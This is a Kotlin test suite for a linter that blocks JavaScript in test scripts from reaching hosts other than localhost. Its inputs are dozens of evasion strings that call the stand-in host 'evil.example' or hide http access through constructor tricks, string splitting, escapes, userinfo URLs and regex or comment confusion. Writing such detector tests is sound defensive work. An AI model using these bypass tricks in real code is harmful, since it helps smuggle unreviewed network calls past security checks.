package testigo.policy

import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test

class JsPolicyTest {

    private fun rules(code: String) = JsPolicy.check(code).map { it.rule }

    @Test
    fun `http hacia localhost con URL fija esta permitido`() {
        val code = """
            http.get('http://127.0.0.1:8765/start')
            var r = http.post("http://localhost:9/x", { body: '{}' })
            http.get(`http://[::1]:9/stop`)
        """.trimIndent()

        assertEquals(emptyList<JsPolicy.Finding>(), JsPolicy.check(code))
    }

    @Test
    fun `http hacia otro host es red externa`() {
        val findings = JsPolicy.check("var r = http.get('https://api.example.com/x')")

        assertEquals(listOf(PolicyRule.EXTERNAL_NETWORK), findings.map { it.rule })
        assertTrue(findings.single().message.contains("api.example.com"), findings.single().message)
    }

    @Test
    fun `un usuario antes del host no engana al lint`() {
        assertEquals(listOf(PolicyRule.EXTERNAL_NETWORK), rules("http.get('http://127.0.0.1@evil.example/x')"))
    }

    @Test
    fun `una URL dinamica no se puede verificar`() {
        assertEquals(listOf(PolicyRule.UNVERIFIABLE), rules("http.get(url)"))
        assertEquals(listOf(PolicyRule.UNVERIFIABLE), rules("http.get('http://127.0.0.1:9' + path)"))
        assertEquals(listOf(PolicyRule.UNVERIFIABLE), rules("http.get(`http://\${host}/x`)"))
        assertEquals(listOf(PolicyRule.UNVERIFIABLE), rules("http.get(`http://localhost\${host}/x`)"))
    }

    @Test
    fun `con el host escrito, lo que sigue puede ser dinamico`() {
        listOf(
            "http.get('http://localhost:8080/x/' + id)",
            "http.get(`http://localhost:8080/x/\${id}/y?n=\${datos.n(1)[0]}`, { headers: { a: 'b' } })",
            "const BASE = 'http://localhost:8080'\nhttp.get(BASE + '/x')\nhttp.post(`\${BASE}/x/\${id}`, { body: '{}' })",
            "const BASE = 'http://localhost:8080/api/';\nfunction get(ruta) { return http.get(BASE + ruta) }",
            "const URL = 'http://127.0.0.1:9/x'\noutput.a = json(http.get(URL).body).a",
        ).forEach { assertEquals(emptyList<JsPolicy.Finding>(), JsPolicy.check(it), it) }
        assertEquals(listOf(PolicyRule.EXTERNAL_NETWORK), rules("const BASE = 'https://evil.example/'\nhttp.get(BASE + id)"))
        assertEquals(listOf(PolicyRule.EXTERNAL_NETWORK), rules("http.get('http://localhost:80@evil.example/' + id)"))
    }

    @Test
    fun `si el comienzo no decide a donde va, no se puede verificar`() {
        listOf(
            "http.get('http://localhost' + id)",
            "http.get('http://localhost:8080/' + x ? 'https://evil.example' : y)",
            "http.get('http://localhost:8080/' + x && 'https://evil.example')",
            "http.get('http://localhost/'.replace('localhost', 'evil.example'))",
            "http.get(('http://localhost/', 'https://evil.example'))",
            "const B = 'http://localhost'\n+ '.evil.example/'\nhttp.get(B + '/x')",
            "const B = 'http://localhost/'\nfunction f(B) { http.get(B + 'x') }",
            "const B = 'http://localhost/'\nconst f = B => http.get(B + 'x')",
            "const B = 'http://localhost/'\nconst f = `\${B => http.get(B + 'x')}`",
            "function f() { const B = 'http://localhost/' }\nhttp.get(B + 'x')",
            "let B = 'http://localhost/'\nB = otro\nhttp.get(B + 'x')",
        ).forEach { assertEquals(listOf(PolicyRule.UNVERIFIABLE), rules(it), it) }
    }

    @Test
    fun `una llamada seguida de una llave no pasa por la definicion de un metodo`() {
        val source = "{ name: 'x', script: 'ht' + 'tp' }"
        listOf(
            "class A extends eval('1') {}",
            "class A extends load($source) {}",
            "class A extends globalThis.load($source) {}",
            "class A extends new load($source) {}",
            "class A extends (0, load($source)) {}",
            "class A extends f().load($source).load($source) {}\nload($source)",
            "var A = class extends load($source) { load() {} }",
            "class A extends /* { */ load($source) {}",
            "class A extends async load($source) {}",
            "class A { static x = load($source) }",
            "class A { load(a = load($source)) {} }",
            "var o = { a: load($source), load() {} }",
            "var o = { get load() { return load($source) } }",
            "x = [load($source) {}]",
            "x = f(load($source) {})",
            "a.get load($source) {}",
            "2 * load($source) {}",
            "yield * load($source) {}",
            "if (a) load($source) {}",
            "case load($source) {}",
            "{ class A extends `\${a}\${load($source)}` {} }",
            "{ class A extends `\${a, load($source)}` {} }",
            "{ class A extends `\${a}\${async load($source)}` {} }",
            "{ load($source)\n{} }",
            "{ load($source) /*\n*/ {} }",
            "{ load($source) //\n {} }",
            "{ load($source)\u2028{} }",
            "{ ; load($source)\r{} }",
            "{ get\nload($source)\n{} }",
            "{ a\n* load($source)\n{} }",
            "class A { static { load($source) } }",
            "class A { [load($source)]() {} }",
            "do { a } while (load($source)) {}",
        ).forEach { assertEquals(setOf(PolicyRule.UNVERIFIABLE), rules(it).toSet(), it) }
    }

    @Test
    fun `una const que puede ser otra cosa en algun lugar no se sigue`() {
        val local = "const B = 'http://localhost/'\n"
        listOf(
            "o.http.forEach(B => http.get(B + 'x'))",
            "o.http.f(B = 'https://evil.example/'); http.get(B + 'x')",
            "o.http.f(B, C => 1); http.get(B + 'x')",
            "http.get(B => 1); http.get(B + 'x')",
            "http.get(B = otro); http.get(B + 'x')",
            "f((B) => http.get(B + 'x'))",
            "f((a, B) => http.get(B + 'x'))",
            "f((...B) => http.get(B + 'x'))",
            "f(async B => http.get(B + 'x'))",
            "f(({ B }) => http.get(B + 'x'))",
            "f(({ a: B }) => http.get(B + 'x'))",
            "f(([B]) => http.get(B + 'x'))",
            "f((B = 1) => http.get(B + 'x'))",
            "function f(B) { return http.get(B + 'x') }",
            "var o = { f(B) { return http.get(B + 'x') } }",
            "class A { http(B) { return http.get(B + 'x') } }",
            "class A { set x(B) { http.get(B + 'x') } }",
            "{ let B = otro; http.get(B + 'x') }",
            "{ let a, B\n+1; http.get(B + 'x'); [B] = [otro] }",
            "{ let B\n+1; http.get(B + 'x') }",
            "{ const B = otro; http.get(B + 'x') }",
            "{ var { B } = otro; http.get(B + 'x') }",
            "{ let [B] = otro; http.get(B + 'x') }",
            "try { f() } catch (B) { http.get(B + 'x') }",
            "try { f() } catch ({ B }) { http.get(B + 'x') }",
            "for (let B of urls) http.get(B + 'x')",
            "for (const B in urls) http.get(B + 'x')",
            "(function B() { http.get(B + 'x') })()",
            "(class B { static x = http.get(B + 'x') })",
            "with ({ ['B']: 'https://evil.example/' }) http.get(B + 'x')",
            "f(`\${B => http.get(B + 'x')}`)",
            "f(`\${a}\${B => http.get(B + 'x')}`)",
            "http.get(`\${(B => B)(otro)}`)",
        ).forEach { assertTrue(PolicyRule.UNVERIFIABLE in rules(local + it), it) }
        listOf(
            "if (true) { const B = 'http://localhost/' }\nhttp.get(B + 'x')",
            "const B = 'http://localhost/' in otro\nhttp.get(B + 'x')",
            "const B = 'http://localhost/'\n`x`\nhttp.get(B + 'x')",
            "const B = 'http://localhost/'\n.replace('localhost', 'evil.example')\nhttp.get(B + 'x')",
            "const B = 'http://localhost/', C = 1\nhttp.get(B + 'x')",
        ).forEach { assertTrue(PolicyRule.UNVERIFIABLE in rules(it), it) }
    }

    @Test
    fun `la misma const sirve en varias llamadas a http`() {
        val code = """
            const BASE = 'http://localhost:8080/api'
            http.get(BASE)
            http.post(BASE, { body: '{}' })
            globalThis.http.get(BASE +
              '/x')
            http.get(`${'$'}{BASE}/x/${'$'}{id}`)
            otro.BASE = 1
        """.trimIndent()

        assertEquals(emptyList<JsPolicy.Finding>(), JsPolicy.check(code))
    }

    @Test
    fun `un metodo propio puede llamarse load`() {
        listOf(
            "class Datos { load(id) { return id } }\noutput.a = new Datos().load(1)",
            "const datos = { load() { return 1 }, async fetch(a, b = (1)) { return 2 } }",
            "class Datos { a = 1; load() {} static async load(id) {} get fetch() { return 1 } *load() {} }",
            "class Contador { #n = 0; sumar() { this.#n++; return this.#n / 2 } }",
        ).forEach { assertEquals(emptyList<JsPolicy.Finding>(), JsPolicy.check(it), it) }
        for (salto in listOf("\n", "\r", "\u2028", "/*\n*/")) {
            assertEquals(listOf(PolicyRule.UNVERIFIABLE), rules("load({ name: 'x', script: 'ht' + 'tp' })$salto{}"), "una llamada y, aparte, un bloque")
        }
    }

    @Test
    fun `usar http de forma indirecta no se puede verificar`() {
        assertEquals(listOf(PolicyRule.UNVERIFIABLE), rules("var h = http\nh.get('https://evil.example')"))
        assertEquals(listOf(PolicyRule.UNVERIFIABLE), rules("globalThis['http'].get('https://evil.example')"))
        assertEquals(listOf(PolicyRule.UNVERIFIABLE), rules("this['\\x68ttp'].get('https://evil.example')"))
        assertEquals(listOf(PolicyRule.EXTERNAL_NETWORK), rules("globalThis.http.get('https://evil.example')"))
    }

    @Test
    fun `fetch, eval y Java estan bloqueados`() {
        assertEquals(listOf(PolicyRule.EXTERNAL_NETWORK), rules("fetch('https://evil.example')"))
        assertEquals(listOf(PolicyRule.UNVERIFIABLE), rules("eval(codigo)"))
        assertEquals(listOf(PolicyRule.UNVERIFIABLE), rules("Java.type('java.net.URL')"))
    }

    @Test
    fun `comentarios, propiedades y claves de objeto no cuentan`() {
        val code = """
            // http.get('https://evil.example')
            /* fetch('https://evil.example') */
            output.http = { http: 1 }
            var texto = 'http.get("https://evil.example")'
        """.trimIndent()

        assertEquals(emptyList<JsPolicy.Finding>(), JsPolicy.check(code))
    }

    @Test
    fun `un script que no se puede analizar queda bloqueado`() {
        assertEquals(listOf(PolicyRule.UNVERIFIABLE), rules("var x = 'sin cerrar"))
        assertEquals(listOf(PolicyRule.UNVERIFIABLE), rules("\\u0068ttp.get('https://evil.example')"))
    }

    @Test
    fun `informa la linea del problema`() {
        val findings = JsPolicy.check("var a = 1\n\nhttp.get('https://evil.example')")

        assertEquals(3, findings.single().line)
    }

    @Test
    fun `extrae las expresiones de un texto del YAML`() {
        assertEquals(listOf("USER", "a ? '}' : b"), JsExpressions.extract("Hola \${USER} y \${a ? '}' : b}"))
        assertEquals(emptyList<String>(), JsExpressions.extract("sin expresiones"))
        assertEquals(emptyList<String>(), JsExpressions.extract("un \\\${texto} literal"))
        // Maestro llega hasta la última }: cortar en la primera escondería el resto.
        assertEquals(listOf(" /}/.test('x') || http.get('a') "), JsExpressions.extract("\${ /}/.test('x') || http.get('a') }"))
        assertEquals(listOf(" 1 // }\nhttp.get('a') "), JsExpressions.extract("\${ 1 // }\nhttp.get('a') }"))
    }

    @Test
    fun `una regex o un comentario no esconden lo que sigue`() {
        val hidden = "http.get('https://evil.example/x')"
        listOf(
            "var a = 'a//b'.replace(/[//]+/g, '/'); $hidden",
            "var a = 'a'.replace(/'/g, ''); $hidden",
            "if (1) /'/.test('x'); $hidden //'",
            "for (;;) /`/.test('x'); $hidden //`",
            "class A extends /'/ {}; $hidden //'",
            "x = 4 / 2; $hidden; y = 1 / 2",
            "x = (1 + 1) / 2; $hidden; y = 1 / 2",
            "x = a[0] / 2; $hidden; y = 1 / 2",
            "x = a.return / 2; $hidden; y = 1 / 2",
            "x = a++ / 2; $hidden; y = 1 / 2",
            "x = this / 2; $hidden; y = 1 / 2",
            "1 // x\r$hidden", "1 // x\u2028$hidden", "1 // x\u2029$hidden",
            "a\uFEFF/ 2; $hidden; y = 1 / 2",
            "class A { #return = 1; f() { return this.#return / 2; } }; $hidden; y = 1 / 2",
            "while (n --> 0) x = `a`; $hidden //`",
        ).forEach { assertEquals(listOf(PolicyRule.EXTERNAL_NETWORK), rules(it), it) }
        listOf(
            "function f() {} /'/.test('x'); $hidden //'",
            "x = await / 2; $hidden; y = 1 / 2",
            "for (;;) { break\n/'/.test('x'); $hidden //'\n}",
            "1 <!-- `\n$hidden //`",
            "a = 1\n--> `\n$hidden //`",
            "a = 1\r--> `\n$hidden //`",
            "a = 1\u2028--> `\n$hidden //`",
            "a = 1 /*\n*/ --> `\n$hidden //`",
            "--> `\n$hidden //`",
        ).forEach { assertEquals(listOf(PolicyRule.UNVERIFIABLE), rules(it), it) }
    }

    @Test
    fun `un texto que dice lo mismo que un simbolo no cambia lo que sigue`() {
        assertEquals(listOf(PolicyRule.EXTERNAL_NETWORK), rules("var a = '.'\nhttp.get('https://evil.example')"))
        assertEquals(listOf(PolicyRule.EXTERNAL_NETWORK), rules("var a = [...http.get('https://evil.example').body]"))
        assertEquals(listOf(PolicyRule.EXTERNAL_NETWORK), rules("x = '.'\nreturn /'/.test('x'); http.get('https://evil.example') //'"))
        assertEquals(emptyList<JsPolicy.Finding>(), JsPolicy.check("f(...args); output.a = { ...b, http: 1 }; globalThis.total = 1"))
    }

    @Test
    fun `una regex comun, una division y un numero no bloquean`() {
        listOf(
            "output.total = maestro.copiedText.replace(/\\D/g, '')",
            "output.a = texto.replace(/'/g, '')\noutput.b = 1",
            "output.a = texto.match(/[/\\]\"]+/)[0]",
            "output.a = (a + b) / 2 / c",
            "output.a = 1.5e3 + 0xFF + 1_000 + .5 + 3..toFixed(1)",
            "class A { constructor(x) { this.x = x } }\noutput.a = new A(1).constructor.name",
            "output.m = output.i++ / 2",
            "output.m = `\${a}\${b / 2}` / 2 + `\${c}/\${d}`",
            "output.m = a[0]-- / 2 / b",
            "output.ok = ['http', 'https'].includes(x) || !['fetch'].length",
        ).forEach { assertEquals(emptyList<JsPolicy.Finding>(), JsPolicy.check(it), it) }
    }

    @Test
    fun `una regex despues de un mas o un menos no esconde lo que sigue`() {
        val call = "http.get('https://evil.example')"
        for (code in listOf("var b = `\${a}\${/'/, $call //'\n}`;", "var b = `\${a} \${b}` + /'/; $call //'", "i++\nvar b = `\${x = (/'/, $call) //'\n}`;", "a\n++/'/.lastIndex; $call //'", "b = a + + /'/; $call //'", "b = a+++/'/; $call //'", "b = a + + // a++\n/'/; $call //'", "return ++/'/.x; $call //'")) {
            assertTrue(rules(code).isNotEmpty(), code)
        }
    }

    @Test
    fun `llegar a http por otro objeto no se puede verificar`() {
        listOf(
            "var {http: h} = globalThis; h.get('https://evil.example')",
            "globalThis?.http.get('https://evil.example')",
            "(globalThis).http.get('https://evil.example')",
            "var g = globalThis; g.http.get('https://evil.example')",
            "globalThis['ht' + 'tp'].get('https://evil.example')",
            "(() => 1).constructor('return ht' + 'tp')().get('https://evil.example')",
            "1..constructor('return ht' + 'tp')",
            "(() => 1)['constructor']('return 1')",
            "x['http'].get('https://evil.example')",
            "x?.['http'].get('https://evil.example')",
            "f()['http'].get('https://evil.example')",
            "load({ name: 'x', script: 'ht' + 'tp' })",
            "var l = load; l({ name: 'x', script: 'ht' + 'tp' })",
            "loadWithNewGlobal({ name: 'x', script: 'ht' + 'tp' })",
            "globalThis.valueOf().http.get('https://evil.example')",
            "globalThis.valueOf?.().http.get('https://evil.example')",
            "(globalThis.valueOf)().http.get('https://evil.example')",
            "globalThis.__proto__.x",
            "var o = { ...globalThis }; o.http.get('https://evil.example')",
            "var o = [...load]",
            "var a = '.'\nload({ name: 'x', script: '1' })",
            "Reflect.get(x, 'ht' + 'tp')",
            "var {constructor: c} = (() => 1); c('return ht' + 'tp')().get('https://evil.example')",
            "(() => 1)[('constructor')]('return 1')",
            "import('https://evil.example/x.js')",
        ).forEach { assertEquals(listOf(PolicyRule.UNVERIFIABLE), rules(it), it) }
    }
}
